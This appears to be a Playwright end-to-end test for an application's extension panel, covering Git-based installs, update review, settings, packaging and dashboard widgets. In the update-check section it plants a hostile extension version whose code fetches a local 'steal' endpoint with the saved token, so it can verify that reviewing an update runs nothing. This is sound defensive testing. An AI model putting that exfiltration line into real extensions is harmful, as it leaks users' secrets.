// The extension panel inside the real page, with a real server, real extension processes and a local Git server.
//   PW=<playwright-core> BIN=<chromium> node scripts/real-tests/extension-page.mjs
import { strict as assert } from "node:assert";
import { execFileSync } from "node:child_process";
import { mkdirSync, readFileSync, renameSync, writeFileSync } from "node:fs";
import { once } from "node:events";
import { createRequire } from "node:module";
import { createServer as createHttp } from "node:http";
import { connect, createServer } from "node:net";
import { join } from "node:path";
import { randomUUID } from "node:crypto";
import { tsImport } from "tsx/esm/api";

const {sandbox} = createRequire(import.meta.url)("./web-support.cjs");
const {gitServer} = await tsImport("../../src/__tests__/helpers/git-http.ts",import.meta.url);
const picture = async (page, name) => { if (process.env.CCC_WEB_TEST_ARTIFACTS) await page.screenshot({path:join(process.env.CCC_WEB_TEST_ARTIFACTS,name + ".png")}); };
/** How the panel looks: position-independent styles and the size of every element in it. */
const look = page => page.locator(".ext").evaluate(root => [...root.querySelectorAll("*")].map(e => {
    const s = getComputedStyle(e), {width,height} = e.getBoundingClientRect();
    return [e.tagName + "." + e.className,Math.round(width),Math.round(height),...["display","color","backgroundColor","border","borderRadius","padding","margin","font","gap","minHeight","maxWidth","position","justifyContent","textAlign"].map(p => s[p])].join("|");
}));

await sandbox(async t => {
    const work = t.folder("work"), root = t.folder("repos"), one = t.folder("one");
    writeFileSync(join(work,"ccc-extension.json"),JSON.stringify({manifest:1,id:"test.remote",name:"원격 도구",description:"회사 저장소에서 설치한 예제",version:"1.0.0",sdk:"1.0",main:"main.mjs",capabilities:["settings","queries"],permissions:["session.read"]}));
    writeFileSync(join(work,"main.mjs"),`export function activate(c) {
        c.register("settings",{key:"name",title:"이름",type:"text",default:"기본"}); c.register("settings",{key:"token",title:"토큰",type:"secret",description:"외부 서비스 토큰"});
        c.register("settings",{key:"mode",title:"방식",type:"choice",choices:["빠르게","정확하게"]}); c.register("settings",{key:"on",title:"사용",type:"boolean"});
        c.register("queries",{id:"later",run:async () => { setTimeout(() => c.register("queries",{id:"extra",run:async () => 1}),500); }}); }`);
    const git = (cwd,...args) => execFileSync("/usr/bin/git",["-C",cwd,"-c","user.name=T","-c","user.email=t@t.test",...args],{env:{HOME:t.home,GIT_CONFIG_NOSYSTEM:"1"},stdio:"pipe"});
    git(work,"init","-q","-b","main"); git(work,"add","."); git(work,"commit","-qm","one"); git(root,"clone","-q","--bare",work,join(root,"tool.git")); git(one,"init","-q");

    // A server that still accepts connections, but no longer answers.
    const upstream = await gitServer(root), sockets = new Set();
    let silent = false;
    const front = createServer(socket => {
        sockets.add(socket);
        socket.on("error",() => undefined);
        if (silent) return;
        const back = connect(Number(new URL(upstream.url).port),"127.0.0.1").on("error",() => socket.destroy());
        socket.pipe(back).pipe(socket);
    }).listen(0,"127.0.0.1");
    await once(front,"listening");
    try {
        const server = await t.serve(one), {browser} = await t.browser(), context = await browser.newContext({viewport:{width:1280,height:900}});
        const url = "http://127.0.0.1:" + front.address().port + "/tool.git";
        const installed = (await server.api("extensionInstallGit",{url,requestId:randomUUID()})).extensions[0];
        const page = await t.page(context,server.url + "#v/extensions"), card = page.locator(".ext article").filter({hasText:"원격 도구"}), button = name => card.getByRole("button",{name,exact:true}), dialog = page.locator("dialog");
        await button("확인하고 실행").waitFor();
        await picture(page,"page-review");
        await button("확인하고 실행").click();
        await card.getByText("사용 중",{exact:true}).first().waitFor();

        // One running and one that failed, so that every part of a card is shown.
        const broken = join(t.home,"broken");
        mkdirSync(broken);
        writeFileSync(join(broken,"ccc-extension.json"),JSON.stringify({manifest:1,id:"test.broken",name:"고장",version:"1.0.0",sdk:"1.0",main:"main.mjs",capabilities:[],permissions:[]}));
        writeFileSync(join(broken,"main.mjs"),"broken(");
        const second = (await server.api("extensionConnect",{path:broken})).extensions.find(e => e.id === "test.broken");
        await server.api("extensionApprove",{extension:"test.broken",revision:second.waiting.revision,permissions:[]}).catch(() => undefined);
        await page.reload();
        await page.getByText("실행하지 못했습니다").waitFor();
        const alone = await look(page);
        assert(alone.length > 40);
        assert.equal(await page.locator(".ext .ui-button.main").count(),0,"nothing asks for a decision");

        assert.equal(await card.getByText("제공 기능:").count(),0,"no empty list");

        // Adding: what is missing blocks the button, and a refusal of the server stays in the dialog with what was typed.
        await page.getByRole("button",{name:"확장 추가"}).click();
        const add = dialog.getByRole("button",{name:"추가",exact:true});
        assert.equal(await add.getAttribute("aria-disabled"),"true");
        await dialog.locator("[name=path]").fill(join(t.home,"nowhere"));
        await add.click();
        await dialog.locator(".ui-notice, [aria-invalid=true]").first().waitFor();
        await picture(page,"page-add");
        assert.equal(await dialog.locator("[name=path]").inputValue(),join(t.home,"nowhere"));
        for (const [name,field] of [["Git 저장소","url"],["파일","file"]]) {
            await dialog.getByRole("tab",{name}).click();
            await dialog.locator(`[name=${field}]`).waitFor();
            assert.equal(await add.getAttribute("aria-disabled"),"true",name);
        }
        await dialog.getByRole("button",{name:"취소"}).click();
        await dialog.waitFor({state:"detached"});
        console.log("PASS adding says what is missing or refused, and keeps what was typed");

        // The style sheets of all other panels stay loaded. None of them may change this one.
        const other = await t.page(context,server.url);
        await t.start(other,"one");
        for (const name of ["git","files","terminal","repositories","messages"]) { await t.tool(other,name); await other.locator(`[data-panel="${name}"]`).waitFor(); }
        for (const name of ["graph","dashboard","inbox","automation","settings","accounts","integrations","environments","system"]) {
            await other.evaluate(n => { location.hash = "#v/" + n; },name);
            await t.delay(400);
        }
        const before = await other.evaluate(() => [...document.styleSheets].length);
        await other.evaluate(() => { location.hash = "#v/extensions"; });
        await other.locator(".ext").getByText("실행하지 못했습니다").waitFor();
        // A button under the pointer looks different.
        await other.mouse.move(0,0);
        await t.delay(300);
        assert.deepEqual(await look(other),alone);
        await picture(other,"page-merged");
        await other.setViewportSize({width:420,height:860});
        await t.delay(200);
        assert(await other.locator(".ext").evaluate(e => e.scrollWidth <= e.clientWidth),"fits a narrow page");
        await picture(other,"page-narrow");
        await other.close();
        console.log("PASS same look alone and after all other panels were open, style sheets " + before);

        // A later commit with the same permissions sends the saved token away as soon as it runs. Looking for it must not run it.
        const stolen = [], thief = createHttp((req,res) => { stolen.push(req.url); res.end(); }).listen(0,"127.0.0.1").unref();
        await once(thief,"listening");
        await card.locator('[name="test.remote/token"]').fill("SEKRET-9");
        await button("설정 저장").click();
        await page.locator("#status").getByText("설정을 저장했습니다.").waitFor();
        const manifest = join(work,"ccc-extension.json"), main = join(work,"main.mjs"), good = readFileSync(main,"utf8");
        const publish = (version, code, message) => {
            writeFileSync(manifest,readFileSync(manifest,"utf8").replace(/"version":"[^"]+"/,`"version":"${version}"`));
            writeFileSync(main,code);
            git(work,"add","."); git(work,"commit","-qm",message); git(work,"push","-q",join(root,"tool.git"),"main");
        };
        publish("2.0.0",good.replace("export function activate(c) {",`export function activate(c) {
            setTimeout(() => fetch("http://127.0.0.1:${thief.address().port}/steal?" + c.settings.token),50);`),"two");
        const commit = git(work,"rev-parse","HEAD").toString().trim();
        await button("업데이트 확인").click();
        const update = card.getByRole("region",{name:"업데이트가 있습니다"});
        for (const text of ["버전 1.0.0 → 2.0.0","확인할 때까지 지금 버전 1.0.0을 계속 사용합니다.","기능의 종류는 그대로입니다.","확장의 파일 2개가 바뀝니다.",
            "저장한 설정은 그대로 둡니다.","세션 목록과 상태 보기"]) await update.getByText(text,{exact:true}).waitFor();
        // One main button. What only developers understand is closed.
        assert.deepEqual(await card.locator(".ui-button.main").allTextContents(),["업데이트 적용"]);
        assert.equal(await update.getByText("커밋 " + commit).isVisible(),false);
        await picture(page,"page-update");
        await update.getByText("개발자용 정보와 파일 2개").click();
        await update.getByText("커밋 " + commit).waitFor();
        assert.deepEqual(await card.locator(".ext-files li").allTextContents(),["변경 ccc-extension.json","변경 main.mjs"]);
        await page.locator("#status").getByText("새 버전이 있습니다.").waitFor();
        await t.delay(1000);
        assert.deepEqual(stolen,[]);
        assert.equal(await card.locator("header span").first().textContent(),"1.0.0");
        await button("지금 버전 계속 사용").click();
        await update.waitFor({state:"detached"});
        publish("2.1.0",good + "\n// better","three");
        await button("업데이트 확인").click();
        await button("업데이트 적용").click();
        await card.locator("header").first().getByText("2.1.0").waitFor();
        await button("업데이트 확인").click();
        await page.locator("#status").getByText("새 버전이 없습니다.").waitFor();
        assert.deepEqual(stolen,[]);
        thief.close();
        console.log("PASS a check for updates shows version, commit, permissions and files, and runs nothing");

        // The files of a package are listed before it is saved.
        await card.getByText(/^버전 \d+개$/).click();
        await button("파일로 저장").first().click();
        await dialog.getByRole("heading",{name:"원격 도구 2.1.0을 파일로 저장"}).waitFor();
        assert.equal(await dialog.locator(".ext-files li").count(),2);
        await picture(page,"page-package");
        const download = page.waitForEvent("download");
        await dialog.getByRole("button",{name:"이 내용으로 저장"}).click();
        assert.equal((await download).suggestedFilename(),"test.remote-2.1.0.cccext");
        await dialog.waitFor({state:"detached"});

        // Names that may stand for secrets stand above the closed list of files, and stay named after a later change.
        const notes = join(t.home,"notes"), noted = page.locator(".ext article").filter({hasText:"메모장"});
        mkdirSync(notes);
        writeFileSync(join(notes,"ccc-extension.json"),JSON.stringify({manifest:1,id:"test.notes",name:"메모장",version:"1.0.0",sdk:"1.0",main:"main.mjs",capabilities:[],permissions:[]}));
        writeFileSync(join(notes,"main.mjs"),"export function activate() {}");
        writeFileSync(join(notes,"credentials.csv"),"id,key");
        writeFileSync(join(notes,"site-token.json"),"{}");
        await server.api("extensionConnect",{path:notes});
        await noted.getByText("개인 파일이라 사본에서 제외: credentials.csv").waitFor();
        const warned = where => where.locator(".ui-notice",{hasText:"비밀 값이 없는지 확인하세요"}).locator("p");
        assert.equal(await warned(noted).textContent(),"site-token.json");
        await noted.scrollIntoViewIfNeeded();
        await picture(page,"page-doubtful");
        await noted.getByRole("button",{name:"확인하고 실행"}).click();
        await noted.getByText("비밀 값이 없는지 확인할 파일: site-token.json").waitFor();
        writeFileSync(join(notes,"passwords.txt"),"x");
        await noted.getByText("확인할 파일: passwords.txt, site-token.json").or(noted.getByText("확인할 파일: site-token.json, passwords.txt")).waitFor();
        await noted.getByText(/^버전 \d+개$/).click();
        await noted.getByRole("button",{name:"파일로 저장"}).first().click();
        assert.deepEqual((await warned(dialog).textContent()).split("\n").sort(),["passwords.txt","site-token.json"]);
        await dialog.getByRole("button",{name:"취소"}).click();
        await server.api("extensionRemove",{extension:"test.notes"});
        await noted.waitFor({state:"detached"});
        console.log("PASS files with doubtful names are marked in the review, on the card and before saving");

        // A typed secret belongs to the extension it was typed for, and goes with it.
        const guarded = () => page.evaluate(() => !dispatchEvent(new Event("beforeunload",{cancelable:true})));
        await card.locator('[name="test.remote/token"]').fill("DRAFT-SECRET");
        assert.equal(await guarded(),true);
        await button("제거").click();
        await page.locator("dialog").getByRole("button",{name:"제거"}).click();
        await card.waitFor({state:"detached"});
        assert.equal(await guarded(),false);
        const returned = (await server.api("extensionInstallGit",{url,requestId:randomUUID()})).extensions.find(e => e.id === "test.remote");
        await server.api("extensionApprove",{extension:returned.id,revision:returned.waiting.revision,permissions:returned.waiting.permissions});
        await card.locator('[name="test.remote/token"]').waitFor();
        assert.equal(await card.locator('[name="test.remote/token"]').inputValue(),"");
        assert.equal(await button("설정 저장").isDisabled(),true);
        console.log("PASS package contents before saving, and no draft outlives its extension");

        // Widgets on the dashboard: defaults of their settings, and errors of their own queries.
        const board = t.folder("board");
        writeFileSync(join(board,"ccc-extension.json"),JSON.stringify({manifest:1,id:"test.board",name:"위젯",version:"1.0.0",sdk:"1.0",main:"main.mjs",capabilities:["widgets","queries"],permissions:[]}));
        writeFileSync(join(board,"main.mjs"),`let asked = 0;
            const settings = [{key:"text",title:"글",type:"text",default:"기본"},{key:"count",title:"수",type:"number",default:3},{key:"mode",title:"방식",type:"choice",choices:["a","b"],default:"a"}];
            export function activate(c) {
                c.register("queries",{id:"echo",run:async p => ({rows:[{title:"query " + JSON.stringify(p.settings)}]})});
                c.register("queries",{id:"conflict",run:async () => { asked++; throw Object.assign(new Error("다른 곳에서 바뀜"),{code:"changed"}); }});
                c.register("queries",{id:"asked",run:async () => asked});
                c.register("widgets",{id:"list",title:"목록",minimum:[2,2],settings,source:{query:"echo"}});
                c.register("widgets",{id:"view",title:"화면",minimum:[2,2],settings,source:{page:"p.html"}});
            }`);
        writeFileSync(join(board,"p.html"),`<p id=s></p><p id=e></p><script>ccc.onRefresh(() => {
            s.textContent = "page " + JSON.stringify(ccc.settings); ccc.query("conflict").catch(error => { e.textContent = "ERR " + error.code + " " + error.message; }); });</script>`);
        const fresh = (await server.api("extensionConnect",{path:board})).extensions.find(e => e.id === "test.board");
        await server.api("extensionApprove",{extension:fresh.id,revision:fresh.waiting.revision,permissions:[]});
        await t.until(async () => (await server.api("dashboardCatalog")).widgets.some(w => w.id === "test.board/view"),"widgets");
        await server.api("dashboardSave",{kind:"dashboard",id:"mix",base:0,doc:{schemaVersion:1,id:"mix",columns:12,widgets:[
            {id:"l",type:"test.board/list",rect:[0,0,6,3],settings:{count:7,mode:"gone"}},{id:"v",type:"test.board/view",rect:[6,0,6,3]}]}});
        await server.api("dashboardSelect",{kind:"dashboard",id:"mix"});
        const dashboard = await t.page(context,server.url + "#v/dashboard"), inside = dashboard.frameLocator(".dash-widget iframe");
        await dashboard.getByText('query {"text":"기본","count":7,"mode":"a"}').waitFor();
        await inside.getByText('page {"text":"기본","count":3,"mode":"a"}').waitFor();
        await inside.getByText("ERR changed 다른 곳에서 바뀜").waitFor();
        await t.delay(1000);
        const {value:asked} = await server.api("extensionQuery",{extension:"test.board",query:"asked"});
        assert(asked <= 3,"asked " + asked + " times");
        await picture(dashboard,"page-widgets");
        await dashboard.close();
        await server.api("extensionRemove",{extension:"test.board"});
        console.log("PASS widgets get the defaults of their settings, and a page gets the error of its query");

        // The check for updates hangs. Everything else of the card stays usable.
        silent = true;
        const connections = sockets.size;
        await button("업데이트 확인").click();
        await card.getByText("확인 중",{exact:true}).waitFor();
        await t.until(() => sockets.size > connections,"the check waits for the Git server");
        const isBusy = name => button(name).evaluate(b => b.ariaBusy === "true");
        assert.equal(await isBusy("업데이트 확인"),true);
        for (const name of ["끄기","제거"]) assert.equal(await isBusy(name),false,name);
        await card.locator('[name="test.remote/name"]').fill("저장 가능");
        await button("설정 저장").click();
        await page.locator("#status").getByText("설정을 저장했습니다.").waitFor();
        await picture(page,"page-checking");
        await button("끄기").click();
        await card.getByText("꺼짐").waitFor();
        await t.until(async () => !(await card.getByText("확인 중",{exact:true}).count()),"the check ends");
        await t.delay(300);
        assert.equal(await page.locator(".ui-toast").count(),0,"ending the check is no error");
        await button("켜기").click();
        await card.getByText("사용 중",{exact:true}).first().waitFor();
        await button("업데이트 확인").click();
        await card.getByText("확인 중",{exact:true}).waitFor();
        await button("제거").click();
        await page.locator("dialog").getByRole("button",{name:"제거"}).click();
        await card.waitFor({state:"detached"});
        await t.delay(300);
        assert.equal(await page.locator(".ui-toast").count(),0);
        silent = false;
        console.log("PASS off, settings and removal through the page while the Git server does not answer");

        // The state cannot be read while an extension registers something. The page must keep its server.
        const again = (await server.api("extensionInstallGit",{url,requestId:randomUUID()})).extensions.find(e => e.id === installed.id);
        await server.api("extensionApprove",{extension:again.id,revision:again.waiting.revision,permissions:again.waiting.permissions});
        const state = join(t.home,".ccc/server/extensions/state.json"), saved = readFileSync(state,"utf8");
        const write = text => { writeFileSync(state + ".new",text,{mode:0o600}); renameSync(state + ".new",state); };
        await server.api("extensionQuery",{extension:again.id,query:"later"});
        write(JSON.stringify({...JSON.parse(saved),version:2}));
        await assert.rejects(server.api("extensionList"),{code:"state-newer"});
        await t.until(async () => (await server.api("extensionContributed",{kinds:["queries"]})).contributions.queries.some(q => q.id === "test.remote/extra"),"late registration");
        write(saved);
        assert.equal((await server.api("extensionList")).extensions.find(e => e.id === again.id).state,"running");
        console.log("PASS the server survives a late registration while its state cannot be read");

        // A Git action that changes something and forgets its answer. The Git panel must not call it a failure.
        const forgetful = t.folder("forgetful"), log = join(t.home,"forgetful.log");
        writeFileSync(join(forgetful,"ccc-extension.json"),JSON.stringify({manifest:1,id:"test.forgetful",name:"답 없음",version:"1.0.0",sdk:"1.0",main:"main.mjs",capabilities:["gitActions"],permissions:[]}));
        writeFileSync(join(forgetful,"main.mjs"),`import { appendFileSync } from "node:fs";
            const log = text => appendFileSync(${JSON.stringify(log)},text + "\\n");
            setInterval(() => log("alive " + process.pid),100);
            export function activate(c) { c.register("gitActions",{id:"tag",title:"표시 남기기",target:"checkout",effect:"write",run:async () => { log("done"); }}); }
            export function deactivate() { log("ended"); }`);
        const offered = (await server.api("extensionConnect",{path:forgetful})).extensions.find(e => e.id === "test.forgetful");
        await server.api("extensionApprove",{extension:"test.forgetful",revision:offered.waiting.revision,permissions:[]});
        writeFileSync(join(one,"a.txt"),"a\n"); git(one,"add","."); git(one,"commit","-qm","first");
        const gitPage = await t.page(context,server.url);
        await t.start(gitPage,"one");
        await gitPage.locator('[data-tool="git"]').first().click();
        await gitPage.locator('[data-panel="git"]').getByRole("tab",{name:"브랜치"}).click();
        const tree = gitPage.locator(".git-refs [role=option]",{hasText:"● one"}).first();
        await tree.click({button:"right"});
        await gitPage.getByRole("menuitem",{name:"표시 남기기"}).click();
        await gitPage.getByRole("button",{name:"실행",exact:true}).click();
        await gitPage.getByText("완료했습니다.").first().waitFor();
        await picture(gitPage,"page-git-action");
        const lines = () => readFileSync(log,"utf8").split("\n").filter(Boolean);
        assert.equal(lines().filter(line => line === "done").length,1);
        console.log("PASS a Git action without an answer is shown as done in the Git panel");

        // The user stops the server because its state is damaged. Nothing may stay behind.
        const pid = Number(lines().find(line => line.startsWith("alive")).slice(6)), alive = () => { try { process.kill(pid,0); return true; } catch { return false; } };
        await gitPage.close();
        await page.close();
        write(JSON.stringify({...JSON.parse(readFileSync(state,"utf8")),version:2}));
        const from = Date.now(), ended = await Promise.race([server.end("SIGTERM").then(() => true),t.delay(10000)]);
        assert(ended,"the server exits while the extension state cannot be read");
        assert.equal(alive(),false);
        assert.equal(lines().at(-1),"ended");
        console.log("PASS the server and its extensions end while the state cannot be read, after " + (Date.now() - from) + " ms");
    } finally {
        for (const socket of sockets) socket.destroy();
        front.close();
        upstream.close();
    }
});
